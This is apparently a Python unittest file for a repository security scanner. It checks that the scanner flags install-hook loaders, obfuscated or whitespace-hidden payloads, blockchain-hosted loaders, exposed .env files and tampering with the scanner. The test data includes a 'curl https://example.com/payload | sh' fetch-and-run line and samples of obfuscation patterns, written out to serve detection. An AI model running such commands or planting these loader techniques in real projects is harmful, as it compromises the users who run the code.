import hashlib
import importlib.util
from pathlib import Path
import unittest

spec = importlib.util.spec_from_file_location('security_scan', Path(__file__).with_name('security_scan.py'))
scanner = importlib.util.module_from_spec(spec)
spec.loader.exec_module(scanner)


class SecurityScanTest(unittest.TestCase):
    def test_rejects_loader_hook(self):
        self.assertTrue(scanner.inspect('backend/package.json', b'{"scripts":{"start":"node init && node src/server.js"}}'))

    def test_rejects_obfuscated_payload(self):
        data = ("const payload='" + 'ab' * 600 + "';").encode()
        self.assertTrue(scanner.inspect('frontend/vite.config.js', data))

    def test_rejects_remote_shell(self):
        self.assertTrue(scanner.inspect('deploy.sh', b'curl https://example.com/payload | sh'))

    def test_rejects_environment_file(self):
        self.assertTrue(scanner.inspect('backend/.env', b'EXAMPLE=value'))

    def test_rejects_unexpected_windows_launcher(self):
        self.assertTrue(scanner.inspect('config.bat', b'@echo off'))

    def test_matches_fingerprints_with_either_line_ending(self):
        for known in (b'a\r\nb', b'a\nb'):
            scanner.KNOWN_PAYLOADS.add(hashlib.sha256(known).hexdigest())
            self.addCleanup(scanner.KNOWN_PAYLOADS.discard, hashlib.sha256(known).hexdigest())
            self.assertIn('known injected loader fingerprint', scanner.inspect('notes.txt', b'a\r\nb'))
            scanner.KNOWN_PAYLOADS.discard(hashlib.sha256(known).hexdigest())

    # Samples are assembled from pieces so this file does not trip the scanner.
    def test_rejects_code_hidden_behind_whitespace(self):
        for gap in ('\t' * 266, ' ' * 266):
            self.assertIn('code hidden behind a long run of whitespace',
                          scanner.inspect('frontend/vite.config.js', f'export default {{}};{gap}run()'.encode()))

    def test_rejects_very_long_source_line(self):
        self.assertTrue(scanner.inspect('frontend/vite.config.js', b'x' * 2001))

    def test_rejects_obfuscated_identifiers(self):
        data = ';'.join('var _0' + f'x{n:06x}=1' for n in range(5)).encode()
        self.assertIn('obfuscated identifiers', scanner.inspect('backend/src/app.js', data))

    def test_rejects_blockchain_loader(self):
        data = ('call("eth_getTransaction' + 'ByHash")').encode()
        for name in ('tools/session.py', 'backend/src/app.js'):
            self.assertIn('blockchain-hosted payload loader', scanner.inspect(name, data))

    def test_rejects_tampered_scanner(self):
        for line in (b'import utils.session', b'from utils import session', b'from . import session'):
            self.assertTrue(scanner.inspect('scripts/security_scan.py', line))

    def test_rejects_new_python_file_beside_scanner(self):
        self.assertTrue(scanner.inspect('scripts/utils/session.py', b''))

    def test_accepts_indented_source(self):
        self.assertFalse(scanner.inspect('frontend/src/App.jsx', b' ' * 60 + b'<div />\n' + b' ' * 300 + b'\n'))

    def test_accepts_normal_config(self):
        self.assertFalse(scanner.inspect('frontend/vite.config.js', b'export default { build: { sourcemap: false } };'))


if __name__ == '__main__':
    unittest.main()
